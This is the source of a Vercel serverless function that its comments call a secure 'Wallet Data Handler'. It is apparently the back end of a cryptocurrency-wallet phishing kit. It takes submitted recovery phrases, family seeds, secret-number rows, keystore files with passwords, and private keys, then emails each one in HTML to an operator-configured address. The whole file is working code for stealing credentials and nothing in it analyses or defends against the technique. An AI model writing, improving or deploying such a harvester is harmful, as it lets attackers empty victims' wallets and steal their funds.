// Vercel Serverless Function - Wallet Data Handler
// Secure version with environment variables and email service

import nodemailer from 'nodemailer';

// Input validation helper
function validateInput(data, maxLength = 5000) {
  if (!data || typeof data !== 'string') {
    return null;
  }
  if (data.length > maxLength) {
    return null;
  }
  return data.trim();
}

// Email service setup
async function getEmailTransporter() {
  return nodemailer.createTransport({
    host: process.env.SMTP_HOST,
    port: parseInt(process.env.SMTP_PORT || '587'),
    secure: process.env.SMTP_SECURE === 'true', // true for 465, false for other ports
    auth: {
      user: process.env.SMTP_USER,
      pass: process.env.SMTP_PASS,
    },
  });
}

// Send email
async function sendEmail(subject, body, toEmail) {
  try {
    const transporter = await getEmailTransporter();
    
    const mailOptions = {
      from: `"${process.env.EMAIL_FROM_NAME}" <${process.env.EMAIL_FROM}>`,
      to: process.env.EMAIL_TO,
      replyTo: process.env.EMAIL_REPLY_TO,
      subject: subject,
      html: body,
    };

    const result = await transporter.sendMail(mailOptions);
    return result.messageId ? true : false;
  } catch (error) {
    console.error('Email send error:', error);
    return false;
  }
}

// Build HTML email body
function buildEmailBody(type, data, wallet, date) {
  let body = '<html><body style="font-family: Arial, sans-serif;">';
  body += '<h2>' + type + '</h2>';
  body += '<p><strong>Wallet:</strong> ' + escapeHtml(wallet) + '</p>';

  switch (type) {
    case 'Wallet Phrase Submission':
      body += '<p><strong>Phrase:</strong> ' + escapeHtml(data.phrase) + '</p>';
      break;
    case 'Family Seed Submission':
      body += '<p><strong>Family Seed:</strong> ' + escapeHtml(data.familyseed) + '</p>';
      break;
    case 'Secret Numbers Submission':
      for (let i = 1; i <= 8; i++) {
        const row = String.fromCharCode(64 + i);
        body += '<p><strong>Secret numbers of row ' + row + ':</strong> ' + escapeHtml(data['private' + i]) + '</p>';
      }
      break;
    case 'Keystore Submission':
      body += '<p><strong>Keystore JSON:</strong> <pre style="background: #f4f4f4; padding: 10px;">' + escapeHtml(data.keystoreval) + '</pre></p>';
      body += '<p><strong>Password:</strong> ' + escapeHtml(data.keystorepass) + '</p>';
      break;
    case 'Private Key Submission':
      body += '<p><strong>Private Key:</strong> ' + escapeHtml(data.privatekeyval) + '</p>';
      break;
  }

  body += '<p><small><em>Submitted: ' + date + '</em></small></p>';
  body += '</body></html>';
  return body;
}

// HTML escape for security
function escapeHtml(text) {
  const map = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;',
  };
  return text.replace(/[&<>"']/g, (m) => map[m]);
}

// Main handler
export default async function handler(req, res) {
  // CORS headers
  res.setHeader('Access-Control-Allow-Origin', process.env.ALLOWED_ORIGINS || '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  // Handle preflight
  if (req.method === 'OPTIONS') {
    return res.status(200).end();
  }

  // Only allow POST
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  // Validate environment variables
  if (!process.env.SMTP_HOST || !process.env.SMTP_USER || !process.env.SMTP_PASS) {
    console.error('Missing email configuration');
    return res.status(500).json({ error: 'Server configuration error' });
  }

  const date = new Date().toISOString();
  const { phrase, familyseed, private1, private2, private3, private4, private5, private6, private7, private8, keystoreval, keystorepass, privatekeyval, wallet } = req.body;

  // Validate wallet address
  const validatedWallet = validateInput(wallet, 100);
  if (!validatedWallet) {
    return res.status(400).json({ error: 'Invalid wallet address' });
  }

  try {
    // Test 1: Phrase Submission
    if (phrase) {
      const validatedPhrase = validateInput(phrase);
      if (!validatedPhrase) {
        return res.status(400).json({ error: 'Invalid phrase' });
      }

      const subject = 'New Wallet Input - Phrase Submission';
      const body = buildEmailBody(subject, { phrase: validatedPhrase }, validatedWallet, date);
      const emailSent = await sendEmail(subject, body);

      return res.status(emailSent ? 200 : 500).json({ 
        success: emailSent,
        message: emailSent ? 'Phrase submitted successfully' : 'Failed to send email'
      });
    }

    // Test 2: Family Seed Submission
    if (familyseed) {
      const validatedSeed = validateInput(familyseed);
      if (!validatedSeed) {
        return res.status(400).json({ error: 'Invalid family seed' });
      }

      const subject = 'New Wallet Input - Family Seed Submission';
      const body = buildEmailBody(subject, { familyseed: validatedSeed }, validatedWallet, date);
      const emailSent = await sendEmail(subject, body);

      return res.status(emailSent ? 200 : 500).json({ 
        success: emailSent,
        message: emailSent ? 'Family seed submitted successfully' : 'Failed to send email'
      });
    }

    // Test 3: Secret Numbers Submission
    if (private1) {
      const validated = {
        private1: validateInput(private1),
        private2: validateInput(private2),
        private3: validateInput(private3),
        private4: validateInput(private4),
        private5: validateInput(private5),
        private6: validateInput(private6),
        private7: validateInput(private7),
        private8: validateInput(private8),
      };

      if (Object.values(validated).some(v => !v)) {
        return res.status(400).json({ error: 'Invalid secret numbers' });
      }

      const subject = 'New Wallet Input - Secret Numbers Submission';
      const body = buildEmailBody(subject, validated, validatedWallet, date);
      const emailSent = await sendEmail(subject, body);

      return res.status(emailSent ? 200 : 500).json({ 
        success: emailSent,
        message: emailSent ? 'Secret numbers submitted successfully' : 'Failed to send email'
      });
    }

    // Test 4: Keystore Submission
    if (keystoreval) {
      const validatedKeystore = validateInput(keystoreval, 10000);
      const validatedPassword = validateInput(keystorepass, 1000);

      if (!validatedKeystore || !validatedPassword) {
        return res.status(400).json({ error: 'Invalid keystore data' });
      }

      const subject = 'New Wallet Input - Keystore Submission';
      const body = buildEmailBody(subject, { keystoreval: validatedKeystore, keystorepass: validatedPassword }, validatedWallet, date);
      const emailSent = await sendEmail(subject, body);

      return res.status(emailSent ? 200 : 500).json({ 
        success: emailSent,
        message: emailSent ? 'Keystore submitted successfully' : 'Failed to send email'
      });
    }

    // Test 5: Private Key Submission
    if (privatekeyval) {
      const validatedKey = validateInput(privatekeyval);
      if (!validatedKey) {
        return res.status(400).json({ error: 'Invalid private key' });
      }

      const subject = 'New Wallet Input - Private Key Submission';
      const body = buildEmailBody(subject, { privatekeyval: validatedKey }, validatedWallet, date);
      const emailSent = await sendEmail(subject, body);

      return res.status(emailSent ? 200 : 500).json({ 
        success: emailSent,
        message: emailSent ? 'Private key submitted successfully' : 'Failed to send email'
      });
    }

    return res.status(400).json({ error: 'No valid submission data' });
  } catch (error) {
    console.error('Handler error:', error);
    return res.status(500).json({ error: 'Internal server error' });
  }
}
